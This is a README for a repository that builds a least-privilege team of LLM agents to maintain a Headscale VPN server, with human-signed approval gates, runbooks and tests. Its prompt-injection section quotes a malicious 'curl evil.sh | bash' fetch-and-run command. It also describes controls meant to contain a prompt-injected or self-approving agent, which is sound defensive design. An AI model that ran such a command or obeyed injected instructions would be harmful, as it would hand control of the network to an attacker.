# Headscale Maintenance Agentic Team (`headscale-ops`)

A complete, tested design and implementation of an **agentic team to run and maintain Headscale** with
minimal human toil and without handing an LLM unconstrained root over your VPN control plane.

Built with **Agent System DSL v1** (strict mode, compiled to a DSH bundle) plus deterministic guardrail
scripts (stdlib Python 3 + bash + OpenSSL + `age`) and reference runbooks for Debian 13 + systemd.

> **What has been verified on this machine (2026-12-31):**
> - `agent-dsl validate`, deterministic `agent-dsl build --check` drift gate — pass.
> - `agent-dsl check` against live DSH `0.3.0-rc.5` runtime via an **isolated scratch `DSH_HOME`** — pass
>   (`ok: true`, `errors: []`; only `W_NO_ENGINE` compiler warning because `agent-dsl` doesn't emit `engines.dsh`).
> - In-process DSH runtime mount test (`test_runtime_bundle.mjs` with scripted `LlmAdapter`, **zero LLM API
>   calls, zero external network**) — pass: all 6 presets mount, `subagent` is offered **only** to `hs-ops-lead`,
>   `write`/`edit` absent on `verifier`/`release-scout`, and all bundled skills load **real hand-written
>   content** (zero placeholder skills).
> - **29 offline unit and wrapper sandbox tests** (26 in `test_offline.py` + 3 in `test_wrappers.py`) pass under both `/usr/bin/python3` (3.13.5, no PyYAML) and Nix
>   Python 3.14.
> - **7 real-binary integration test suites** (each exercised on **both** `v0.29.9` and `v0.30.0-beta.1`,
>   official SHA-256 verified against `checksums.txt`) pass — including real live server policy reload
>   behavior, real registered node summaries with key redaction, real online SQLite backups and **real
>   disaster-recovery boots from backup snapshots**, and preflight confinement tests.
>
> **What has NOT been done (intentionally):** nothing was installed into your live `~/.dsh` profile, no live
> DSH process was restarted or disturbed, no Headscale server was installed as a system service, and no
> scheduled tasks were created. All test binaries and servers ran in temporary directories on loopback.

---

## 1. Read these first

| Document | Contents |
|---|---|
| **[maintenance-analysis.md](maintenance-analysis.md)** | The "why" and "should we automate it" analysis: real maintenance drivers, 16 empirically verified binary pitfalls (several contradict common docs assumptions), task decomposition (deterministic vs LLM vs human), FMEA risk table, token/time cost model, meta-maintenance strategy. |
| **[deploy-debian13.md](deploy-debian13.md)** | Step-by-step secure Headscale deployment on Debian 13 (`/opt/headscale/current` layout, Caddy TLS on 443, loopback-only backend, IPv4+IPv6 firewall, break-glass SSH/out-of-band console, root backup & probe systemd timers, operator Unix accounts/sudoers/root wrappers, isolated DSH ops profile setup). |
| **[runbooks/upgrade.md](runbooks/upgrade.md)** | Patch and minor upgrade runbook (0.29→0.30 end-to-end checklist, client-first floor gate, preflight rules, rollback decision tree with RPO protection). |
| **[runbooks/policy-change.md](runbooks/policy-change.md)** | Git PR → lint → live non-mutating precheck → human-signed reload → post-check flow for `policy.hujson` / `config.yaml`. |
| **[runbooks/incident-triage.md](runbooks/incident-triage.md)** | Operator-facing incident playbook mapped to failure domains and escalation levels (companion to `verifier` skill). |
| **[runbooks/breakglass.md](runbooks/breakglass.md)** | Out-of-band recovery when tailnet ACLs, policy, certs, Noise key, or headscale process lock you out. |

---

## 2. Team topology (6 roles, depth-1 delegation, least privilege)

```
                    Human Operator (laptop) / GitHub Environment Approval
                       │ Ed25519 sign (openssl) / UI click
                       │ (private key NEVER on server or in agent reach)
                       ▼
              approval_gate.py / GitHub Env
                       ▲ verifies                    ┌─────────────────────────┐
                       │                             │ Root timers (NO LLM):   │
                       │                             │ • hs_probe.sh (3 min)   │
                       │                             │ • hs_root_backup.sh     │
                       │                             │   (nightly, age enc.)   │
                       │                             └───────────┬─────────────┘
                       │ only calls wrappers/CI                  │ writes probe.json /
                       │                                         │ inventory.json
        ┌──────────────┴─────────────────────────────────────────┼─────────────────────────┐
        │                                                         ▼                         │
        │   ┌──────────────────────────────┐     delegates (depth 1, allowedAgentPresets)     │
        │   │ hs-ops-lead (preset: lead)   ├───────────────────────────────┐                  │
        │   │ allow: read,glob,grep,write, │                                 │                  │
        │   │ edit,bash,skill,subagent     │                                 │                  │
        │   └──────────┬───────────────────┘                                 │                  │
        │              │ (default subagent target = read-only release-scout) │                  │
        │  ┌───────────┼──────────────┬───────────────────┬────────────────┐ │                │
        ▼  ▼           ▼              ▼                   ▼                ▼ ▼                │
  ┌───────────────┐ ┌───────────────────────┐ ┌──────────────────────┐ ┌───────────────────┐ │
  │ release-scout │ │ policy-guardian       │ │ migration-engineer   │ │ operator          │ │
  │ research      │ │ repo-write            │ │ repo-write           │ │ operate           │ │
  │ NO bash/write │ │ NO prod rights; edits │ │ staging temp dirs &  │ │ invoke CI env or  │ │
  │ web_search/   │ │ policy/config in git  │ │ isolated loopback    │ │ root wrappers     │ │
  │ web_fetch     │ │ worktrees only        │ │ servers only         │ │ ONLY              │ │
  │ reads         │ │                       │ │                      │ │ no self-approval  │ │
  │ inventory.json│ └───────────────────────┘ └──────────────────────┘ └─────────┬─────────┘ │
  └───────────────┘                                                                │ apply     │
                                                                                   ▼           │
  ┌─────────────────────────────────────────────────────────────────────────────────────────┐ │
  │ hs-ops-verifier (preset: verifier)                                                      │ │
  │ allow: read,glob,grep,bash,skill (NO write, NO edit, NO subagent)                       │ │
  │ • Post-change verification: health + live-policy-check --file + nodes-summary + systemd │ │
  │   (checks ExecMainStatus==78; never blind-restarts)                                     │◄┘ independent of operator
  │ • Event-driven incident triage (woken by probe OnFailure webhook / XMPP, never polling) │ │
  └─────────────────────────────────────────────────────────────────────────────────────────┘
```

### Roles and hard tool boundaries (verified at runtime in `test_runtime_bundle.mjs`)

| Role ID | Preset | Profile | Resolved `allow` | Delegation (`delegatesTo`) | Bundled skills |
|---|---|---|---|---|---|
| `lead` | `hs-ops-lead` | `orchestrate` | `bash, edit, glob, grep, read, skill, subagent, write` | `[release-scout, policy-guardian, migration-engineer, operator, verifier]` (default `agentPreset` = read-only `hs-ops-release-scout`) | `hs-maintenance-playbook`, `hs-operator-gates` |
| `release-scout` | `hs-ops-release-scout` | `research` | `glob, grep, read, skill, web_fetch, web_search` (**no `bash`, no `write`**) | `[]` (no `subagent` in allow) | `hs-release-intel`, `hs-maintenance-playbook` |
| `policy-guardian` | `hs-ops-policy-guardian` | `repo-write` | `bash, edit, glob, grep, read, skill, write` | `[]` | `hs-policy-governance`, `hs-maintenance-playbook` |
| `migration-engineer` | `hs-ops-migration-engineer` | `repo-write` | `bash, edit, glob, grep, read, skill, write` | `[]` | `hs-migration-rehearsal`, `hs-backup-restore`, `hs-maintenance-playbook` |
| `operator` | `hs-ops-operator` | `operate` | `bash, glob, grep, read, skill, write` (no `edit`) | `[]` | `hs-operator-gates`, `hs-maintenance-playbook` |
| `verifier` | `hs-ops-verifier` | `verify` | `bash, glob, grep, read, skill` (**no `write`/`edit`**) | `[]` | `hs-incident-verify`, `hs-maintenance-playbook` |

**Why this topology is the right size:**
- **Smallest topology that separates 4 incompatible privilege/trust domains:** external untrusted web input
  (`release-scout`), repo/staging writes (`policy-guardian`, `migration-engineer`), production apply
  (`operator`), and independent verification (`verifier`). Plus one non-executing coordinator (`lead`).
  `operator` does not write plans (`lead`/`migration-engineer` do), does not review policy (`policy-guardian`
  does), does not sign approvals (human does), and does not declare verification (`verifier` does).
- **Prompt-injection containment:** the role fetching public GitHub issues/advisories/release pages
  (`release-scout`) has **no shell and no file write**. A malicious README or GitHub issue saying "run
  `curl evil.sh | bash`" hits a dead end — `release-scout` can only return markdown/JSON text. `lead` treats
  that text as untrusted data; executable steps come from **reviewed scripts in root-owned directories and
  human-signed manifests**.
- **Delegation is structurally bounded to depth 1:** in strict mode `agent-dsl` emits `tool-subagent` with
  `allowedAgentPresets` = only the 5 child presets (sorted) for `lead`, and mounts `tool-subagent` for no
  other role. Because `subagent` is also omitted from every leaf's native `allow`, the native registry
  (`tool-registry-native`) hard-blocks `subagent` for leaves — verified in-process at runtime.
- **Skills never become placeholders:** strict mode compiles `<manifest>/skills/<name>/SKILL.md` into every
  listing preset's bundle directory (`16` skill files total). We verified in-process that `skill` tool
  returns our hand-written playbooks and never generic placeholder text. (Minimal mode was deliberately
  rejected because `agent-dsl` minimal mode ignores hand-written skill source files.)

---

## 3. Layers of enforcement (because tool allowlists are not sandboxes)

| Layer | Mechanism | Protects against |
|---|---|---|
| 1. Tool availability (hard) | `@deepseek-ai/dsh-tool-registry-native` `config.allow` — native name intersection. Leaf roles don't have `subagent`; `verifier`/`release-scout` don't have `write`/`edit`; `release-scout` doesn't have `bash`. | Accidental wrong-tool calls by agents; uncontrolled subagent spawning; `release-scout` executing local shell from web prompt injection. |
| 2. Interface discipline (script-enforced) | `hs_ctl.sh` exposes **read/validate verbs only** — no mutating verbs exist in its code. Runs every `headscale` call under `timeout`, never calls `headscale help`, never runs 0.29 `configtest` on non-isolated paths, fails closed on unknown series. `nodes-summary` strips keys/IPs. | Wrong CLI flags across 0.29/0.30, slow/hung CLI calls (#3639), accidentally parsing `null` or dumping `machineKey` into context, running DB-mutating `configtest`. |
| 3. Unix permissions & read-only code | `headscale` runs as `headscale` user with `ProtectSystem=strict`, `ReadWritePaths=/var/lib/headscale`, `UMask=0077`. Agents run as unprivileged `hsops-*` users with **no write access** to `/etc/headscale`, `/var/lib/headscale`, `/usr/local/libexec/hs-ops`, or `$HS_OPS_HOME` scripts. `sudoers` allows `hsops-operator` only `sudo -n` for exact wrapper paths. | Editing approval logic or scripts to bypass checks, writing policy files directly, tampering with DB. |
| 4. Cryptographic human approval | `approval_gate.py` verifies OpenSSL Ed25519 detached signature over canonical JSON of `hs-ops-change/v1` manifest. Binds exact `binary_sha256`, `policy_sha256`, pre-change `backup_manifest_sha256`, target host `sha256(/etc/machine-id)`, short `issued_at..expires_at` window, and unique `run_id` consumed atomically under `flock` replay ledger. Strict mode requires root-owned non-writable pubkey/ledger and pinned SPKI SHA-256 fingerprint. | Self-approval by an LLM (no private key access), manifest edits after human review, expired approvals, cross-host replay, double-execution after partial failure. |
| 5. CI Environment approval (`ci-gated`, recommended default) | GitHub Actions `environment: production` with required human reviewers, branch restricted to `main`, `concurrency` serializing prod deploys without cancel-in-progress, `precheck` job running linters *before* human review so humans only review green candidates. Agents never hold prod SSH keys. | Even a completely prompt-injected `operator` cannot deploy without a human clicking Approve in GitHub. |
| 6. Safe rollback boundaries (in wrappers) | Policy wrapper auto-restores previous **policy file** on reload/smoke failure (safe — never DB schema). Release wrapper auto-flips symlink back **only** on same-series non-minor-jump failures; on minor-jump smoke failure it leaves service **stopped** with `manual_rollback_required: true` — never boots old binary on migrated DB, never silently restores old DB over new writes. | Catastrophic "helpful" rollback destroying newly registered nodes/keys or corrupting migrated SQLite. |

### Known limits (be honest about them)
- **Wrappers in this repo are tested reference implementations, not magically installed protection.**
  Protection applies only after a human installs `$HS_OPS_HOME` and `/usr/local/libexec/hs-ops` root-owned
  and non-writable by agent Unix accounts, configures `sudoers`, and keeps human private keys off the VPS.
- `agent-dsl` strict mode only includes `maxDepth` in `manifest.generated.json` (it writes `maxDepth` into
  `tool-subagent` config only in minimal mode). We enforce depth 1 structurally via leaf `subagent` exclusion
  — tested in-process — not via prompt wording.
- `hs_ctl.sh` supports series `0.29` and `0.30`. A future `0.31` returns `exit 3` (`unsupported headscale
  series`) by design until someone rehearses and adds its CLI mappings and runs the real-binary test suite.
- `release-scout` having no `bash` means `lead` must provide fleet inventory file paths from the read-only
  `inventory.json` export produced by root timers — it cannot query the live server directly. That is a
  deliberate, safe decoupling.

---

## 4. Four workflows end-to-end (how the team actually runs)

### Workflow A — Weekly release & security review (low human effort)
1. **Trigger:** human runs a scheduled task / cron calling the ops DSH profile non-interactively
   (e.g. `dsh --profile hs-ops` headless prompt or an XMPP msgboard mention to `lead`), or sends `lead` a
   message in the DSH session. (Nothing is scheduled automatically by building this repo.)
2. `lead` creates an evidence dir `<state>/<date>-release-check/` and spawns `release-scout` with links to
   GitHub release/advisory pages and paths to root-exported `inventory.json`.
3. `release-scout` returns cited release/advisory digest (channel, `min_client_version`, breaking config/CLI/
   policy items, clients below floor, upgrade chain). `lead` writes `release-digest.md`.
4. If update recommended: `lead` delegates to `policy-guardian` (if policy/config updates needed → PR branch)
   and `migration-engineer` (downloads & checksum-verifies candidate binary in temp dir, runs rehearsals on
   online-backed-up snapshot copies + restore-to-old-version proof, emits `rehearsal-report.json` + manifest
   draft with all hashes).
5. `lead` writes `plan.md` + frozen `release-manifest.json` and asks **human** to review + sign (or open PR to
   infra repo for `ci-gated` path). At this point human work is reading one crisp digest + plan and approving.

### Workflow B — Policy or config change (safe against allow-all and 0.29 failed-test apply)
1. Human (or agent `policy-guardian` after human prompt) requests change. `lead` spawns `policy-guardian`.
2. `policy-guardian` edits `policy.hujson`/`config.yaml` in an isolated git worktree (branch `<agent>/<task>`,
   never `master`), runs `hs_policy_lint.py --strict-warnings` and `hs_config_lint.py --target ... --binary ...`
   until 0 errors, runs `hs_ctl.sh policy-check` (and `policy-dry-run` on 0.30 staging) and writes tests
   (knowing live tag/user `tests` need live nodes!). Opens PR or hands diff + sha256 to `lead`.
3. Human merges PR (or inspects diff) and signs `policy-sync` manifest with `approval_gate.py sign` binding
   exact `policy_sha256` and `host_id_sha256`.
4. `lead` delegates to `operator`, who runs `apply-policy.sh` (or dispatches the `ci-gated` workflow).
   Wrapper re-lints, runs non-mutating live prechecks (`policy-check` on 0.29, `check policy` + `policy-dry-run`
   on 0.30), verifies signature dry-run, consumes `run_id` under deployment lock, installs policy atomically,
   reloads, and verifies `live-policy-check --file`. On failure it restores previous policy **file** and
   reloads, reporting rollback status.
5. `lead` then asks `verifier` (independent) to run post-change gates (`health`, `live-policy-check --file`,
   `policy-check` live tests on 0.29, `nodes-summary` vs baseline). Only `verifier`'s `pass` closes the change.

### Workflow C — Minor upgrade (e.g. 0.29.x → 0.30.y stable once released)
1. `release-scout` flags min-client floor (`1.80`→`1.86`) and `clients-below-floor` from inventory. Human
   upgrades lagging phones/laptops/servers **first on old coordinator**.
2. `migration-engineer` performs full pre-upgrade checklist (in `hs-migration-rehearsal` skill & `runbooks/upgrade.md`):
   policy history export, `nodes backfillips` on 0.29 if prefixes ever changed, prefix/address containment
   check, policy pre-check against **0.30 candidate binary** (`check policy` — catches `ssh dst autogroup:member`
   startup killers!), candidate config migration (`check all` offline on exact candidate config file),
   systemd unit/drop-in migration (`Type=notify`, `RestartPreventExitStatus=78`, drop `CAP_CHOWN`), and full
   isolated rehearsal proving both migrated server and restored pre-migration snapshot on old binary work.
3. Pre-change online backup created (`hs_root_backup.sh` / `hs_backup.py create` — fresh `< 1h` snapshot).
   Human signs `upgrade` manifest binding `binary_sha256`, `config_sha256` (if config changes), `policy_sha256`,
   `backup_manifest_sha256`, host machine-id hash, short expiry.
4. `operator` applies via `apply-release.sh` (or CI `environment: production`). Wrapper verifies staged binary
   reports exact `target_version` and checksum, runs offline preflight before stopping service, locks out
   concurrent deploys via `flock`, applies atomically, starts and smokes.
5. `verifier` independently runs all post-change gates. On minor-jump smoke failure, service is left **stopped**
   (never auto-booted old binary onto migrated DB) and `lead` pages human for explicit `rollback` manifest +
   snapshot restore runbook (`runbooks/upgrade.md` §Rollback).

### Workflow D — Incident at 3am (anomaly-driven, zero LLM polling)
1. `headscale-probe.timer` runs `hs_probe.sh` every 3 min (no LLM). It detects `ExecMainStatus=78` or
   `live-policy-check` failure (allow-all / policy drift) or `/health` non-200 and exits nonzero, writing
   `probe.json` to `/var/lib/hs-ops-export/probe.json` (mode `0644`).
2. Systemd `OnFailure=` triggers a small wake hook (documented in `deploy-debian13.md` and
   `runbooks/incident-triage.md`): options are an XMPP message to an `agent-xmpp` room with `dsh-xmpp-wake`
   wake plugin targeting the ops profile's `lead`/`verifier` session, or a local HTTP webhook into DSH. Human
   is also notified directly (XMPP/ntfy/email — alert human in parallel, never rely solely on agent wake).
3. `lead` wakes, delegates read-only triage to `verifier` (who reads `probe.json`, journal tail via redacted
   `journalctl --no-pager`, `systemctl show`, `hs_ctl.sh` checks). `verifier` returns severity, root-cause
   hypotheses, and exact runbook reference. Human receives a crisp alert with "DO NOT" warnings (e.g. do not
   restart-loop exit 78; allow-all active — restore policy immediately) and approves any gated fix.

---

## 5. Repository layout (all files in this deliverable)

```
ops/headscale/
  README.md                        # This file — architecture, topology, security model, install & usage
  maintenance-analysis.md          # Deep maintenance analysis, verified binary pitfalls, FMEA, costs
  deploy-debian13.md               # Production Debian 13 deployment + root timers + operator OS/sudo setup
  agent-team.yml                   # Strict Agent System DSL v1 manifest (source of truth for presets)
  bundle/                          # Compiled agent-dsl bundle (build --check clean; 16 real SKILL.md files)
  skills/<7 skills>/SKILL.md       # Hand-written playbooks compiled verbatim into bundle (strict mode)
  examples/
    policy.example.hujson          # Least-privilege reference policy (0 lint errors/warnings; passes 0.30 check policy)
    policy.bad-allow-all.hujson    # Negative fixture `{}`
    policy.bad-footguns.hujson     # Negative fixture with verified footguns
    config.0.29.example.yaml       # Verified with real 0.29.9 configtest in isolated temp preflight
    config.0.30.example.yaml       # Verified with real 0.30.0-beta.1 `check all` offline
    derp.local-drill.yaml          # Local loopback-only DERP map for hermetic drills (never for prod)
    github-workflow-production.yml # Mode A `ci-gated` GitHub Actions workflow (`environment: production`)
    systemd/                       # Reference hardened units/drop-ins/timers for headscale, backup, probe
  runbooks/
    upgrade.md, policy-change.md, incident-triage.md, breakglass.md
  scripts/
    hujson_util.py                 # Stdlib HuJSON parser preserving string URLs (// and /* */ and trailing commas)
    yaml_subset.py                 # Fail-closed stdlib YAML subset parser/dumper (octal aware, no PyYAML needed)
    hs_policy_lint.py              # Policy footgun linter (allow-all, danger-all, postures, ipsets, SSH/tests footguns)
    hs_config_lint.py              # Config footgun linter + safe binary preflight (0.30 check all / 0.29 isolated tempdir)
    hs_nodes_summary.py            # Normalizes 0.29/0.30 node JSON, strips keys/IPs, handles `null` empty output
    live_policy_summary.py         # Normalizes 0.29 raw policy vs 0.30 `{"policy": "<string>"}` wrapper; catches allow-all
    hs_backup.py                   # Online WAL-safe SQLite backup + age streaming + safe tar extract + restore verify
    hs_probe.sh                    # Deterministic read-only probe (health, live policy+drift, systemd, disk, backup age)
    hs_root_backup.sh              # Root backup timer entrypoint (age required) + non-secret inventory.json export
    hs_ctl.sh                      # Version-aware non-mutating wrapper around headscale CLI + HTTP /health
    approval_gate.py               # OpenSSL Ed25519 human signature gate + machine-id + expiry + flock replay ledger
    verify_bundle.sh               # One-command full verification harness (offline, real-binary, DSH runtime, agent-dsl check)
    wrappers/
      apply-policy.sh              # Root wrapper for policy-sync with human signature & safe file rollback
      apply-release.sh             # Root wrapper for upgrades/same-series rollbacks with minor-jump safety guards
    tests/
      test_offline.py              # 26 offline unit tests (stdlib only, works with Python 3.13 and 3.14)
      test_wrappers.py             # End-to-end root wrapper tests in --test-root sandboxes
      test_real_binaries.py        # Real 0.29.9 & 0.30.0-beta.1 binary integration tests (loopback only)
      test_runtime_bundle.mjs      # In-process DSH runtime preset/skill mount test (scripted LLM, zero API calls)
      fixtures/                    # Upstream shipped config-example.yaml files for parser regression tests
```

---

## 6. Running verification yourself

From the worktree root (`/home/kirakira/code/agent-native-os/.agents/worktrees/lead-headscale-ops-team`):

```sh
# Offline unit + wrapper tests only (no downloads, no DSH runtime needed):
python3 -m unittest discover -s ops/headscale/scripts/tests -p 'test_offline.py' -v
python3 -m unittest discover -s ops/headscale/scripts/tests -p 'test_wrappers.py' -v

# Full harness — downloads official v0.29.9 & v0.30.0-beta.1 test binaries into a private dir you choose,
# SHA-256 verifies against release checksums.txt, and runs all 6 stages:
ops/headscale/scripts/verify_bundle.sh \
  --fetch-test-binaries "$PWD/.test-bins" \
  --dsl-dir /home/kirakira/Documents/deepseek-harness/default-workspace/dsh-agent-system-dsl
rm -rf "$PWD/.test-bins"   # after inspecting results, remove downloaded test binaries

# Or skip DSH runtime checks (just scripts + real binaries):
ops/headscale/scripts/verify_bundle.sh --real-binaries-dir /path/to/verified/bins --skip-runtime-check
```
Rebuilding the bundle after editing `agent-team.yml` or `skills/*/SKILL.md`:
```sh
DSL=/home/kirakira/Documents/deepseek-harness/default-workspace/dsh-agent-system-dsl
node "$DSL/bin/agent-dsl.js" validate ops/headscale/agent-team.yml --json
node "$DSL/bin/agent-dsl.js" build ops/headscale/agent-team.yml -o ops/headscale/bundle
node "$DSL/bin/agent-dsl.js" build ops/headscale/agent-team.yml -o ops/headscale/bundle --check
```
Commit both `agent-team.yml` (plus `skills/`) and `bundle/` so `build --check` acts as a CI drift gate.

---

## 7. Installing the agent team into an isolated DSH profile (safe, never touches your live `web` profile)

**Prerequisites in the DSH profile you choose:** create a **dedicated custom profile from the shipped
`headless` template** (contains `bash-sandbox`, `shell-env`, `subagent`, `tool-web`, etc. — all verified
present via `--dump-config`). Do **not** install into your live `~/.dsh/profiles/web` while testing.

### Option 1 — Scratch `DSH_HOME` (zero risk to `~/.dsh`, recommended first run)

Use a separate OS account or temporary `DSH_HOME` so the maintenance profile's sessions, skills, schedules,
and state never mix with your interactive GUI profile:

```sh
# Example with a scratch DSH_HOME under a dedicated ops directory:
export DSH_HOME=/var/lib/hs-ops/dsh-home     # or a path under your user home you choose
mkdir -p "$DSH_HOME"
dsh --profile hs-ops --from-default-profile headless --dump-config > "$DSH_HOME/init-check.yml"
```

Then install the bundle. Two ways:
1. Standard path (if `pnpm` works in your environment):
   ```sh
   # Run from a regular shell without sandbox restrictions on pnpm's store:
   dsh plugin --profile hs-ops add /abs/path/to/ops/headscale/bundle
   ```
   *(Note: on this host from inside our bash sandbox, `dsh plugin add` failed inside `pnpm`'s
   `StoreIndex.openDatabase` — a pnpm store SQLite/permission error, not a bundle error. If you hit that in
   your shell too, run `pnpm store status` or check `$PNPM_HOME` / store permissions, or use Option 2's local
   link method below which does not invoke pnpm.)*
2. Local link path (no pnpm store write — same mechanism our `verify_bundle.sh` tested for `agent-dsl check`):
   ```sh
   BUNDLE=/abs/path/to/ops/headscale/bundle
   PKG="$(python3 -c 'import json,sys; print(json.load(open(sys.argv[1]))["name"])' "$BUNDLE/package.json")"
   PROF="$DSH_HOME/profiles/hs-ops"
   mkdir -p "$PROF/node_modules/@local"
   ln -sfn "$BUNDLE" "$PROF/node_modules/$PKG"
   python3 - "$PROF/package.json" "$PKG" "$BUNDLE" <<'PY'
import json, sys
p, pkg, bdir = sys.argv[1:4]
d = json.load(open(p))
d.setdefault('dependencies', {})[pkg] = 'link:' + bdir
b = d['dsh']['profile']['bundles']
if pkg not in b:
    b.append(pkg)
json.dump(d, open(p, 'w'), indent=2)
PY

   # Validate composed runtime BEFORE launching anything live:
   node /home/kirakira/Documents/deepseek-harness/default-workspace/dsh-agent-system-dsl/bin/agent-dsl.js \
     check ops/headscale/agent-team.yml --dsh "$(command -v dsh)" --profile hs-ops --json
   ```
   Expect `{"ok": true, "errors": [], "warnings": [{"code": "W_NO_ENGINE", ...}]}`.

### Booting the lead interactively or headless (human-supervised Phase 0/1)

In a terminal with `DSH_HOME` pointing to that dedicated ops home:
- Interactive TUI/REPL (if profile supports app args; `dsh --profile hs-ops --help`):
  launch DSH with the profile and select preset **`hs-ops-lead`** (or start a session with `agentPreset: "hs-ops-lead"`).
- Programmatic/headless (if `dsh` app args support a one-shot prompt — check `dsh --profile hs-ops --help`
  for app flags in your DSH build rather than assuming a flag name):
  pass a self-contained work order JSON following `hs-maintenance-playbook` §4:
  - `work_order_id`, `kind: "release-intel"`, `evidence_dir` (an `hsops` user-writable dir, mode `0700`),
    `target_series`, read-only input paths (`inventory.json`), and explicit scope: **shadow/advisory only,
    do not call `operator` until human signs**.

### Option 2 — Running on a separate management host or under a dedicated Unix user

Best practice for real autonomy: run the DSH ops profile on a **management workstation or small management
host**, not on the Headscale VPS itself (and never inside untrusted agent cells):
- Unix user `hsops` (or distinct users per role trust group if you isolate profiles further: e.g. run
  `release-scout`-only advisory sessions under a user with no network tools to prod, and `operator` sessions
  under `hsops-operator` which has the narrow `sudoers` rule for `/usr/local/libexec/hs-ops/*`).
- Environment passed into profile: `HS_OPS_HOME=/opt/headscale-ops` (root-owned read-only checkout of
  `ops/headscale`), `PATH` normal system paths (`python3` → `/usr/bin/python3` works — stdlib only).
- Model / sandbox settings are profile-level concerns (the DSL does not set model, sandbox, or approval
  config — keep DSH sandbox `workspace-write` or `read-only` where appropriate, and remember DSH file sandbox
  restrictions apply to agent tools whereas root wrappers via `sudo` run outside the DSH file sandbox as root —
  which is **why** wrappers must verify signatures and restrict arguments rigorously).

---

## 8. Adoption roadmap (earn trust before expanding autonomy)

| Phase | Duration | Agent permissions in practice | Human involvement | Exit criteria to advance |
|---|---|---|---|---|
| **Phase 0 — Shadow / advisory** | 1–2 weeks | Run only `lead`, `release-scout`, `policy-guardian` (worktrees only), `migration-engineer` (temp loopback only), `verifier` (read-only). **Do not expose `operator` to scheduling/triggers; invoke `lead` with instructions to stop at PR + plan.** | Human applies all prod changes manually using runbooks; weekly restore drill supervised by agent. | Restore drill passes 100% of weeks; linters have no false-positive blocks on valid policy; `verify_bundle.sh` green. |
| **Phase 1 — Human-gated execution** | 4+ weeks | `operator` allowed on demand (human-initiated prompts only) in **`ci-gated`** (`environment: production`) or **`local-wrapper`** mode with human Ed25519 signatures. | Human reviews PR + signs manifest / clicks Approve in GitHub UI for every prod change (typically minutes per week). | ≥4 clean upgrades/policy changes with zero signature rejections except deliberate negative tests; zero unexpected policy rollbacks; restore drills 100%. |
| **Phase 2 — Bounded non-destructive automation (optional)** | Ongoing | Keep human signature for upgrades, rollbacks, and policy ACL changes. Only allow automatic *detection & diagnosis* via `hs_probe.sh` `OnFailure=` wake + incident escalation; optionally allow non-LLM systemd `Restart=always` recovery (which doesn't use agents at all). | Human responds to paged incident digests with recommended next steps already tested in staging. | Sustained low-noise alerts; mean time to human decision drops because evidence packet is complete on first page. |

**Key recommendation:** for Headscale, stopping at **Phase 1** (agents do everything except final human
approval) is the sweet spot. Binary upgrades are 1–2/month and policy PRs are deliberate — human approval
takes a few minutes, while signatures and wrappers eliminate the catastrophic risks that make people fear
automated maintenance in the first place. Full hands-off binary migrations buy little time and keep
irreversible DB risk on the table.
